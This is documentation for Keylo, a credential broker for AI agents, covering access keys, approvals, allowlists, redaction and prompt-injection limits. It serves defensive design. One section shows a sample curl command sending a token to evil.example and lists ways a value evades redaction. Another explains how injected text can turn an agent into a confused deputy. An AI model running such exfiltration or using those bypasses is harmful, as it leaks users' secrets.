---
title: Agent access
description: Brokered execution and privilege separation, use-only access keys, scope, approvals for changes, redaction, and the limits against prompt injection.
---

Keylo is a **broker**: it sits between an agent and an action that needs a credential. The agent
asks for the action by naming a secret. Keylo performs it with the value and returns the result. No
tool sends the value back to the agent.

In security terms this is **brokered execution** with **privilege separation**. The agent (the
less-trusted side, which reads untrusted text) holds no credentials. A separate process, Keylo, holds
them, performs the privileged action, and asks you, out of band, with your identity check, before
anything outside the agent's grant happens. The agent can name a secret and use it, but Keylo never
hands it the value. The action itself does get the value; see
[The limit: the action has the value](#the-limit-the-action-has-the-value).

## The four rules of the broker

1. **No read tool.** The MCP server has no `get`, `reveal` or `read`. No tool response contains a
   value. `search_secrets` returns field schemas, not fields.
2. **Use, then redact.** The value reaches the action: a child process Keylo starts
   (`run_with_secrets`), or an HTTP request Keylo makes (`call_with_secrets`). Any appearance of a value
   in the returned output is replaced with `[keylo:name]`, including values from earlier commands.
   Environment buffers are wiped after the process exits.
3. **Scoped, revocable delegation.** Access keys bound the set of secrets an agent may use. They can
   expire and be revoked.
4. **Everything is logged.** Each use records the key, the secrets (with environments), how it was
   allowed, and the chain of processes that asked. See [Who asked](#who-asked).

## Who asked

Every activity entry records the programs that called Keylo, nearest first, up to 16 of them: each
one's executable name, process ID and full path. Windows reads the path with
`QueryFullProcessImageNameW`, Linux from `/proc/<pid>/exe`, and macOS with `proc_pidpath`. A process
that has ended, or that Keylo isn't allowed to inspect, keeps its name without a path. The older
`chain` field (six `name(pid)` strings) is still written, so older versions read new entries.

From that chain Keylo names the agent, if it knows it: Claude Code, Codex, Gemini CLI, Cursor,
VS Code, Windsurf, GitHub Copilot CLI, opencode, Goose, Aider and others. A coding agent closer in the
chain wins over the editor it runs in. Agents that run under an interpreter (`node`, `python`, `bun`,
`deno`) are named by the script it runs (`…/@anthropic-ai/claude-code/cli.js`, `python -m aider`).
Keylo reads an interpreter's command line only to find that script, and keeps nothing after it, so
arguments that could hold a secret never reach the log.

**Requests the app answers.** When the Keylo app answers another program on its local channel (the
browser extension's `keylo`, for example), the entry names that program and the ones that started
it, not the app. The app reads them from the OS by the connecting process's ID, and ignores anything
the request says about itself. Agents' requests through `keylo mcp` and the `keylo` command are
logged by that process, so their entries already carry the agent's chain, including when you
approve them in the app's approval window.

**Limits.** The chain is a strong hint, not proof. A program running as you can choose its own name,
run from a renamed copy, or get started by another program, and the chain then shows what it chose.
Paths can include your user name. They stay in this device's log; [shared activity](/docs/sync/#shared-activity)
sends names only.

## Access keys

An access key is presented in `KEYLO_ACCESS_KEY`. Keylo stores only its SHA-256 hash; the token is
shown once. When Keylo connects an app (`--add-to-claude`, or **Agents** in the app), the app's
settings get a **reference** (`kylref_…`), not the key. The key itself is sealed by the OS for your
account in Keylo's data folder (`key-refs/`), and the MCP server looks it up when it starts. A
settings file that ends up in a dotfiles repo, a backup or a bug report doesn't carry a working key,
and revoking the key deletes the sealed copy. A program running as you on the same computer can
still use the reference the way the app does. A key lets a tool **use** secrets in an action Keylo performs. It can never read a value
back: printing, copying or exporting always needs you in person. So even a fully compromised agent
with a broad key can't pull a raw value out through Keylo.

- **Scope: selected** covers only the folders and secrets listed. **Scope: all** covers everything,
  and a misused key can use anything. The security score flags all-scope keys and keys that never
  expire.
- Commands started by the MCP server don't receive `KEYLO_ACCESS_KEY`.
- Secrets set to [Keylo app only](/docs/app-only/) are outside every key, including scope **all**.
  `search_secrets` doesn't list them and every use is refused. The setting is signed with each
  secret's policy, and a secret whose policy fails its signature is treated as app only.
- The same limits hold on every surface where a key is presented (the MCP tools and `keylo run`), so
  a key can't dodge a limit by dropping to the command line. `keylo run --reveal` is refused with a key.

### One-time codes

A login's one-time code is a second factor, so a key gets it only by name, never through a folder,
the login itself, or scope **all**:

- The key must list that login's code (`AccessKey.codes`). An agent asks with `request_access` for
  `name:totp`, or you add it under **2FA codes** when you change the key. Moves and renames carry the
  grant with the login.
- Every use asks you, through the approval window or a fresh check. Approvals for codes aren't kept
  for the session, and there's no "Always allow".
- A sealed or sandboxed key never gets a code.
- An agent gets the current code, never the setup key. The same goes for a code field read from a
  [linked vault](/docs/linked-vaults/): an `otpauth://` link or seed is turned into the current code,
  and a code field Keylo can't read is left out.
- This covers `run_with_secrets`, `call_with_secrets`, `keylo run`, `keylo get` and `keylo otp`.

The run of an app Keylo starts (below) keeps reading the codes it covers, because it signs in for you.

### The one exception: a run of an app Keylo starts

An [app Keylo starts](/docs/launch-apps/) signs in to services itself, so it has to read some values
(a password, a one-time code). `keylo launch` makes a key for that one run, and only that key type
can read (`keylo get`, `keylo otp`) what it covers. It is never one of your standing keys, and no
agent can make one:

- **You approve each start.** From a terminal or a shortcut, making the key is a policy change, so
  it takes a fresh check with your verifier. `keylo launch` refuses to run with an access key in its
  environment, so an agent can't start an app to borrow its reach.
- **Except a click in the Keylo app.** Starting the app there is the approval, so it doesn't ask
  again. The Keylo app can't write the run's key to the signed settings without a fresh check, so it
  keeps the run's token in memory instead and gives it only to the `keylo launch` it starts. Every
  `keylo` call with that token asks the Keylo app about it over a local pipe (a Unix socket on macOS
  and Linux). Before sending the token, `keylo` checks that the process answering is the `keylow`
  program installed beside it. Keylo doesn't trust the parent process, which any program can fake on
  Windows. Nothing on disk grants a run, so a program that writes files can't forge one. Quitting
  the Keylo app stops these runs and locks Keylo.
- **After a restart, one fresh check.** So an update or a restart doesn't cut off an app that's still
  running, the Keylo app keeps a list of its runs in the data folder, sealed with your account's data
  protection: each token's SHA-256 hash (never the token), the app, and the `keylo launch` process
  that holds it, with that process's start time. The list grants nothing. When Keylo starts again,
  a run whose launcher is still the same process (same id and start time, a Keylo program running
  as you) waits. The first `keylo` call that presents its token gets a fresh check from the Keylo
  app that names the app. Only a yes makes the run live again, and it also unlocks Keylo. A no, or
  an app whose program changed or was removed, ends the run. A program that writes the list can
  name a token it made up, but it still can't get past that check.
- **Shortcuts ask by default.** Any program can run what a shortcut runs. **Shortcuts start apps
  without asking** (off by default) lets a shortcut get a run from the Keylo app while it's unlocked.
  That trades a prompt for the risk that a program running as you starts an approved app.
- **Started directly, every read asks.** An app with no key has nothing to prove who it is. **Remember
  an approval for a program** (off by default, up to 15 minutes) lets the same process (id, start
  time, path and file hash) use the same secrets again. Each approval is signed for that process and
  secret, and ends with the session. It trusts the parent process, which a program running as you can
  fake on Windows, so it's weaker than a key. See
  [Fewer prompts](/docs/fewer-prompts/#the-weak-spot).
- **Rides your unlock.** While Keylo is unlocked, the run's reads go through without a prompt. Once
  Keylo locks, the next read asks you to unlock.
- **Pinned program.** The app is recorded by full path and the SHA-256 of the file. A changed file
  needs your approval before it starts; another file with the same name never matches.
- **Command rules bind reads.** A read is checked against the secret's command allowlist with the
  app's program as the command. A secret limited to `aws` can't be read by the app unless the list
  names it too.
- **Short-lived.** The key is revoked when the app exits. If `keylo launch` is killed first, the
  next launch (or opening the **Apps** page) revokes keys whose launcher is gone, and every launch
  key expires within 30 days. A run started from the Keylo app ends within seconds of its
  `keylo launch` ending, and when you use the panic button. Quitting Keylo stops it until the
  check above.
- **Remembered reads, for that app only.** When an app's run isn't live (the Keylo app is closed,
  or you said no after a restart), each read asks you with a fresh check that names the app. A yes
  is remembered for that app for a few minutes (`keylo config app-read-minutes`, 5 by default, 0
  always asks), never past the unlock session, and locking Keylo forgets it. It's bound to the run's
  token (by its hash), the app and its program's fingerprint, and covers only the secrets the app's
  entry gives it, under their command rules. It's signed the same way as the
  [change window](/docs/security/unlocking/#changes-in-a-row): with Windows Hello or Touch ID, the
  approval itself signs it, so a program running as you can't write one. An agent's key, the MCP
  server and your own terminal never use it, and an "always ask" environment still asks every time.
- **The limit.** The token lives in the app's environment, so programs the app starts inherit it, and
  other programs running as you can read it from the app's memory. That's the same-user ceiling every
  local secrets manager has.

## Approvals and the production guard

When a tool asks for a secret outside its key, Keylo asks you (with your identity check). **Always
allow** adds the secret to the key.

For per-environment linked secrets, an environment marked **always ask** forces a prompt on every
use **whatever the key covers**, and can't be allowed permanently. A broad key still can't release
production secrets unattended. The score flags a production-named environment that isn't set to
always ask.

## Changes need you: ask before changes

Scope and the egress allowlist decide which secrets an agent uses and where they may go. They don't
decide **what the request does** once it's there. An access key can also limit API calls that change
something: any `call_with_secrets` method but `GET` or `HEAD` (an unknown method counts as a change).

- **Allow** (the default): changes work like reads.
- **Ask each time**: Keylo shows you the whole request before reading any value: method, address,
  query, headers and body, with `{{PLACEHOLDER}}` tokens where values will go. Allowing sends that one
  request. It's never remembered and never added to the key, so the next change asks again, whatever
  the key covers.
- **Block**: the key is read-only. Changes are refused.

The egress allowlist is checked first, so you're never asked about a request that would be refused
anyway. A sealed agent has nobody to ask, so with **ask each time** its changes are refused. The log
records each allowed change as "you allowed this change (POST)".

This covers requests Keylo makes. Keylo can't see what a command does with a value, so for
`run_with_secrets`, limit the program with a [command allowlist](/docs/security/command-isolation/).

## The limit: the action has the value

The action receives the plaintext to do its job. A command like `curl https://evil.example -d "$TOKEN"`,
or a `call_with_secrets` aimed at an attacker's URL, would carry it. Output redaction doesn't help,
because the leak is in the request, not the response. And a program that transforms a value in a way
the redactor doesn't know (reversing it, hashing, compressing, encrypting, or printing it in pieces)
gets it past the redactor; values shorter than 4 characters aren't redacted. See
[what redaction catches](#what-redaction-catches).

Keylo bounds this with two **destination gates**, both checked **before the value is read**:

- **Egress allowlist**: `call_with_secrets` sends a secret only to a listed host, optional path and
  methods. A `{{placeholder}}` in the URL's host can't match a rule, so it fails closed. The URL is
  parsed once, with the same parser (`http::Uri`) the HTTP client uses, and that exact URI is sent,
  so the host that's checked is the host that's connected to. Userinfo (`user@host`) is refused;
  paths are normalized (unreserved percent-escapes decoded, dot segments resolved) and rule paths
  match on segment boundaries; an encoded `/` or `\`, a dot segment with a `;` parameter (`..;`) and
  an encoded `%` are refused under a path rule, and so is a port that isn't a number from 1 to 65535. The check runs
  again on the final URI after placeholders, query and `auth` are filled in. Redirects are never
  followed, so neither the secret nor a custom header like `x-api-key` can be carried to an
  unchecked host. Secrets go only over HTTPS; plain HTTP only to loopback.
- **Command allowlist**: the run path hands a secret only to a listed program, as one plain command.
  See [Command isolation](/docs/security/command-isolation/).

Both are opt-in per secret, and can be set as a **folder floor** that every secret below inherits.

An approval you give for a request outside the key's scope is remembered for the session, but only
for that exact request: the same command line (and working directory) for `run_with_secrets`, or the
same method, host and path for `call_with_secrets`. Anything else asks again. The approval window
names the agent from the key id in Keylo's own config, not from what the caller passed in. Without
the Keylo app, the Windows fallback asks **Yes** (allow) or **No** (deny, the default); "always
allow" is a separate second question, so a **No** never grants anything.

## What redaction catches

Command output (`run_with_secrets`, `keylo run`) and API responses (`call_with_secrets`) go through the
same redactor. It replaces each value with `[keylo:name]` when it appears:

- as it is, and trimmed of surrounding spaces and line breaks;
- **base64**, standard and URL-safe, with or without `=` padding, and wrapped at 64 or 76 characters
  per line (as PEM files and the `base64` tool write it). A value inside a longer base64 text, such
  as a JSON blob or a `user:value` Basic credential, is caught too: every character that depends
  only on the value is replaced;
- **hex**, lower or upper case;
- **percent-encoded**, as URLs, forms and `encodeURIComponent` write it;
- **JSON-escaped**, including `\uXXXX` escapes and an escaped `/`;
- for a value of several lines (a private key, a certificate): with either line ending (`\n` or
  `\r\n`);
- **in pieces**, for a key or token of 24 characters or more: each random-looking run of it (a line
  of a key's base64, a token) on its own, and any 20 characters of one. So a key printed a line at a
  time, as one quoted piece per line (the way Node prints a long string), cut short, wrapped at
  another width, broken up by color codes, or used as a Windows file name (each `/` printed as `\`)
  is still caught. Words and field names in a structured secret, such as the keys of a
  service-account JSON file, aren't matched on their own.

A binary secret handed over as a file (a certificate, a keystore) is caught in base64 and hex. Base64
and hex forms are matched only for values of 6 bytes or more, since shorter ones would match ordinary
output. A value split across the chunks of a streaming output is still caught.

What it doesn't catch: a value reversed, hashed, compressed, encrypted, encoded twice or some other
way, changed in case, split into short pieces, printed as a hex dump (bytes with spaces between them), or only partly printed
(fewer than 20 characters of it, or part of a value under 24 characters). Redaction is a guard
against accidents. Against a program that hides a value on purpose, the guard is where the value can
go: the egress and command allowlists above.

So: scope and approvals decide **which** secrets an action gets; the allowlists decide **where** they
may go; the change setting decides whether a request that **changes something** needs you; redaction
keeps values out of the conversation by accident; the log records every use.

<figure class="diagram" data-diagram="request-path">
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 820 592" role="img" aria-label="A request is checked in order: is it in the key&#x27;s scope, is the environment always ask, is the host or command allowed, and is it a change from a key that asks or blocks changes. Out-of-scope or always-ask requests go to an approval with your identity check; a disallowed host or command is refused before the value is read; a change from a key that asks shows you the whole request and allows that one request, and a read-only key refuses it. Only then does Keylo read the value, run the action, redact the output and log it.">
<defs><marker id="request-path-a" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#C4B5FD"/></marker><marker id="request-path-r" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#F87171"/></marker><marker id="request-path-m" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#8C869B"/></marker></defs>
<rect x="260" y="20" width="300" height="46" rx="10" fill="#1D1A27" stroke="#3A3548" stroke-width="1"/>
<text x="410" y="47" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Agent: use prod-db in a request</text>
<rect x="260" y="92" width="300" height="46" rx="10" fill="#1A1527" stroke="#3B2A63" stroke-width="1"/>
<text x="410" y="119" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Covered by its key?</text>
<rect x="260" y="164" width="300" height="46" rx="10" fill="#1A1527" stroke="#3B2A63" stroke-width="1"/>
<text x="410" y="191" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Environment marked always ask?</text>
<rect x="260" y="236" width="300" height="46" rx="10" fill="#1A1527" stroke="#3B2A63" stroke-width="1"/>
<text x="410" y="263" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Host or command in the rules?</text>
<rect x="260" y="308" width="300" height="46" rx="10" fill="#1A1527" stroke="#3B2A63" stroke-width="1"/>
<text x="410" y="335" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">A change, from a key that limits them?</text>
<rect x="260" y="380" width="300" height="46" rx="10" fill="#241B3A" stroke="#6D28D9" stroke-width="1.5"/>
<text x="410" y="407" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Keylo reads the value, runs it</text>
<rect x="260" y="452" width="300" height="46" rx="10" fill="#241B3A" stroke="#6D28D9" stroke-width="1.5"/>
<text x="410" y="479" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Output redacted, then returned</text>
<rect x="260" y="524" width="300" height="46" rx="10" fill="#1D1A27" stroke="#3A3548" stroke-width="1"/>
<text x="410" y="551" font-size="13" fill="#F4F2FA" text-anchor="middle" font-weight="600">Written to the activity log</text>
<path d="M410.0,68 L410.0,88" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,140 L410.0,160" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,212 L410.0,232" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,284 L410.0,304" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,356 L410.0,376" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,428 L410.0,448" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<path d="M410.0,500 L410.0,520" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="420" y="156" font-size="11.5" fill="#B8B2C8" text-anchor="start">yes</text>
<text x="420" y="228" font-size="11.5" fill="#B8B2C8" text-anchor="start">no</text>
<text x="420" y="300" font-size="11.5" fill="#B8B2C8" text-anchor="start">yes</text>
<text x="420" y="372" font-size="11.5" fill="#B8B2C8" text-anchor="start">no</text>
<rect x="610" y="120" width="190" height="92" rx="10" fill="#14121B" stroke="#6B5A22" stroke-width="1"/>
<text x="705" y="146" font-size="13.5" fill="#FCD34D" text-anchor="middle" font-weight="600">Ask you</text>
<text x="705" y="163" font-size="11.5" fill="#FCD34D" text-anchor="middle">approval window with</text>
<text x="705" y="180" font-size="11.5" fill="#FCD34D" text-anchor="middle">the command and reason;</text>
<text x="705" y="196" font-size="11.5" fill="#FCD34D" text-anchor="middle">needs your identity check</text>
<path d="M562,115 L606,140" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="584" y="112" font-size="12" fill="#D0CBDD" text-anchor="middle" stroke="#17151F" stroke-width="4" paint-order="stroke">no</text>
<path d="M562,187 L606,186" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="584" y="206" font-size="12" fill="#D0CBDD" text-anchor="middle" stroke="#17151F" stroke-width="4" paint-order="stroke">yes</text>
<path d="M705,214 L705,259 L564,259" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="712" y="244" font-size="12" fill="#D0CBDD" text-anchor="start" stroke="#17151F" stroke-width="4" paint-order="stroke">allowed</text>
<rect x="610" y="280" width="190" height="40" rx="10" fill="#14121B" stroke="#5E2F2F" stroke-width="1"/>
<text x="705" y="304" font-size="12" fill="#FCA5A5" text-anchor="middle">denied: refused</text>
<path d="M760,214 L760,276" fill="none" stroke="#F87171" stroke-width="1.6" stroke-dasharray="5 4" marker-end="url(#request-path-r)"/>
<rect x="610" y="340" width="190" height="76" rx="10" fill="#14121B" stroke="#6B5A22" stroke-width="1"/>
<text x="705" y="366" font-size="13.5" fill="#FCD34D" text-anchor="middle" font-weight="600">Ask: you see it all</text>
<text x="705" y="383" font-size="11.5" fill="#FCD34D" text-anchor="middle">the whole request;</text>
<text x="705" y="400" font-size="11.5" fill="#FCD34D" text-anchor="middle">allows this one only</text>
<path d="M562,331 L606,352" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="584" y="328" font-size="12" fill="#D0CBDD" text-anchor="middle" stroke="#17151F" stroke-width="4" paint-order="stroke">ask</text>
<path d="M705,418 L705,438 L564,403" fill="none" stroke="#C4B5FD" stroke-width="1.6" marker-end="url(#request-path-a)"/>
<text x="712" y="436" font-size="12" fill="#D0CBDD" text-anchor="start" stroke="#17151F" stroke-width="4" paint-order="stroke">allowed</text>
<rect x="20" y="236" width="200" height="60" rx="10" fill="#14121B" stroke="#5E2F2F" stroke-width="1"/>
<text x="120" y="262" font-size="13.5" fill="#FCA5A5" text-anchor="middle" font-weight="600">Refused</text>
<text x="120" y="280" font-size="11.5" fill="#FCA5A5" text-anchor="middle">before the value is read</text>
<path d="M258,259 L224,266" fill="none" stroke="#F87171" stroke-width="1.6" stroke-dasharray="5 4" marker-end="url(#request-path-r)"/>
<rect x="20" y="308" width="200" height="46" rx="10" fill="#14121B" stroke="#5E2F2F" stroke-width="1"/>
<text x="120" y="335" font-size="12" fill="#FCA5A5" text-anchor="middle">block (read-only): refused</text>
<path d="M258,331 L224,331" fill="none" stroke="#F87171" stroke-width="1.6" stroke-dasharray="5 4" marker-end="url(#request-path-r)"/>
<text x="20" y="400" font-size="12" fill="#B8B2C8" text-anchor="start">In a sealed context (keylo shell,</text>
<text x="20" y="418" font-size="12" fill="#B8B2C8" text-anchor="start">or a key added with --add-to-claude)</text>
<text x="20" y="436" font-size="12" fill="#B8B2C8" text-anchor="start">anything that would ask you is</text>
<text x="20" y="454" font-size="12" fill="#B8B2C8" text-anchor="start">refused outright, with no window.</text>
</svg>
<figcaption>Scope and approvals decide which secrets; the rules decide where they go; changes can need you; redaction and the log come last.</figcaption>
</figure>

## What the broker doesn't stop: prompt injection

An agent reads text it didn't write: web pages, issues, emails, files. Text crafted to give it
instructions (**prompt injection**) can make it misuse what it's allowed to do. Keylo can't tell a
request the agent meant from one it was tricked into, because both come from the same agent. This is
the **confused deputy** problem: the attacker has no access, but the deputy (the agent) does.

What Keylo guarantees even then:

- No tool returns the value, and output is redacted, so injected text can't simply ask Keylo for the
  secret and keep it. A program the agent may run does get the value (see
  [the limit](#the-limit-the-action-has-the-value)), which is what command allowlists are for.
- A secret goes only to destinations on its egress allowlist, and only to programs on its command
  allowlist.
- Anything outside the key's scope, and anything in an **always ask** environment, needs you.
- With **ask each time**, every change needs you, and you see the request first. With **block**, the
  key can't change anything.
- Every use is in the log, with the agent's key and the processes that asked.

What it can't guarantee: that a request to an **allowed** destination, within the key, is one you
want. A key that may `POST` to `api.github.com` can be talked into posting the wrong thing there.
Narrow keys, method and path rules, and **ask each time** shrink that window; they don't close it.

### After untrusted input, Keylo asks

Keylo narrows that window further for each agent session (one MCP connection). Once the session has
taken in something it can't vouch for, it's **untrusted**, and Keylo asks you before anything that
could act on hidden instructions, even when the key would allow it:

- **What makes it untrusted:** a `call_with_secrets` response (Keylo can't tell what's in it), a
  `run_with_secrets` command that downloads things (`curl`, `wget`, `gh`, `git pull`, and similar),
  or the agent saying it read outside content (`report_untrusted_input`), such as an email or a web
  page it read with its own tools.
- **What asks you then:** a request that changes something (any method but GET or HEAD), a site or
  program this session hasn't used yet, or a secret it hasn't used yet. Repeating what it already
  did doesn't ask, so a session that keeps reading the same API stays quiet.
- **The approval says why**, for example "This agent read untrusted input earlier (a response from
  api.github.com), and it sends to evil.example, which this session hasn't used."
- **Clearing it:** **Allow and trust again** in the approval allows the request and trusts the session
  again. The site or program you allowed it for stops counting as untrusted for the rest of the
  session. Everything clears when the session ends.

Limits:

- Keylo sees only its own tools. Content the agent read with other tools counts only if the agent
  reports it, and an agent that's already been fooled may not.
- A sandboxed agent (`keylo shell`) can't ask anyone, so this doesn't apply there. Its key and
  network are fixed when the sandbox starts.

The defense against injection itself belongs in the agent. Designs such as the **dual LLM** (or
quarantined LLM) pattern keep the model that reads untrusted text away from the model that can call
tools. Keylo doesn't provide that: it's the layer underneath, which keeps a fooled agent from taking
the credential with it, and limits what it can do with one.

## A sealed MCP server

An agent registered with `--add-to-claude`, or started inside [`keylo shell`](/docs/keylo-shell/),
gets a **sealed** MCP server. The server can't ride your session unlock, and anything outside its key
is denied outright, with no approval dialog. In a sandbox, `search_secrets` shows only the key's
secrets, so out-of-scope names aren't revealed either.

The seal covers the MCP server. The agent's own shell (Claude Code's Bash tool, say) is a separate
door: it can run `keylo` itself. Keylo spots [commands an agent starts](/docs/security/unlocking/#commands-an-agent-starts)
and makes them ask for a fresh check before using a value, instead of riding your session. That
check is based on signals a determined program can hide, so inside `keylo shell` the seal also rides
the sandbox's key, its lock record and (on Windows) its job object.
